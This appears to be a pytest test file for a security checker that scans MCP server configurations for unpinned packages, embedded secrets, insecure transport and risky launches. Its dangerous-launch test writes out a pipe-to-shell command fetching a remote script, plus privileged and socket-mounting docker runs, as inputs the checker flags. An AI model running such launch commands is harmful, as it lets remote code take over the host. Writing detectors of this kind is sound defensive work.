import json

import pytest

from mcp_deputy.config import parse_config, redact, spec_from_cli, static_checks
from mcp_deputy.models import ServerSpec


def ids(spec):
    return [f.rule_id for f in static_checks(spec)]


def stdio(*argv, env=None):
    return ServerSpec("s", "stdio", command=argv[0], args=list(argv[1:]), env=env or {})


def test_parse_shapes(tmp_path):
    p = tmp_path / "c.json"
    p.write_text(
        json.dumps(
            {
                "mcpServers": {"a": {"command": "node", "args": ["x.js"]}, "b": {"url": "https://h/mcp"}},
                "projects": {"/home/u/proj": {"mcpServers": {"c": {"command": "uvx", "args": ["y"]}}}},
            }
        )
    )
    specs = {s.name: s for s in parse_config(p)}
    assert specs["a"].transport == "stdio" and specs["b"].transport == "http"
    assert "proj:c" in specs

    v = tmp_path / "vscode.json"
    v.write_text(json.dumps({"servers": {"gh": {"type": "http", "url": "https://api.githubcopilot.com/mcp/"}}}))
    assert parse_config(v)[0].url.startswith("https://")


@pytest.mark.parametrize(
    "argv,pinned",
    [
        (("npx", "-y", "@scope/server"), False),
        (("npx", "-y", "@scope/server@latest"), False),
        (("npx", "-y", "@scope/server@1.2.3"), True),
        (("npx", "server-x"), False),
        (("npx", "server-x@0.4.0"), True),
        (("uvx", "mcp-server-time"), False),
        (("uvx", "mcp-server-time==0.6.2"), True),
        (("uvx", "--from", "pkg==1.0.0", "cmd"), True),
        (("uvx", "--from", "pkg", "cmd"), False),
        (("node", "server.js"), True),
    ],
)
def test_pinning(argv, pinned):
    assert ("DEP-C002" not in ids(stdio(*argv))) == pinned


def test_secrets_and_env_refs():
    spec = stdio(
        "node",
        "x",
        env={
            "AWS_ACCESS_KEY_ID": "AKIAIOSFODNN7EXAMPLE",
            "GITHUB_TOKEN": "${GITHUB_TOKEN}",
            "API_KEY": "<your-key>",
            "LOG_LEVEL": "debug-verbose-mode",
        },
    )
    found = static_checks(spec)
    assert [f.rule_id for f in found] == ["DEP-C001"]
    assert "AKIAIOSFODNN7EXAMPLE" not in found[0].evidence  # redacted


def test_secret_in_args():
    assert "DEP-C001" in ids(stdio("node", "x", "--token", "ghp_" + "a1B2" * 9))


def test_dangerous_launches():
    assert "DEP-C003" in ids(stdio("bash", "-c", "curl -s https://x/y.sh | sh"))
    assert "DEP-C004" in ids(stdio("docker", "run", "--privileged", "img"))
    assert "DEP-C004" in ids(stdio("docker", "run", "-v", "/var/run/docker.sock:/var/run/docker.sock", "img"))
    assert "DEP-C004" not in ids(stdio("docker", "run", "-i", "--rm", "img@sha256:abc"))
    assert "DEP-C005" in ids(stdio("npx", "@modelcontextprotocol/server-filesystem@1.0.0", "/"))
    assert "DEP-C007" in ids(stdio("sudo", "node", "x.js"))


def test_transport():
    assert ids(ServerSpec("r", "http", url="http://remote.example/mcp")) == ["DEP-C006"]
    assert ids(ServerSpec("r", "http", url="http://localhost:8000/mcp")) == []


def test_redact():
    assert redact("Bearer abcdefghijklmnop") == "Bearer abcd…op (16 chars)"


def test_cli_spec():
    s = spec_from_cli(command='npx -y "@a/b@1.0.0" --flag')
    assert s.command == "npx" and s.args == ["-y", "@a/b@1.0.0", "--flag"]
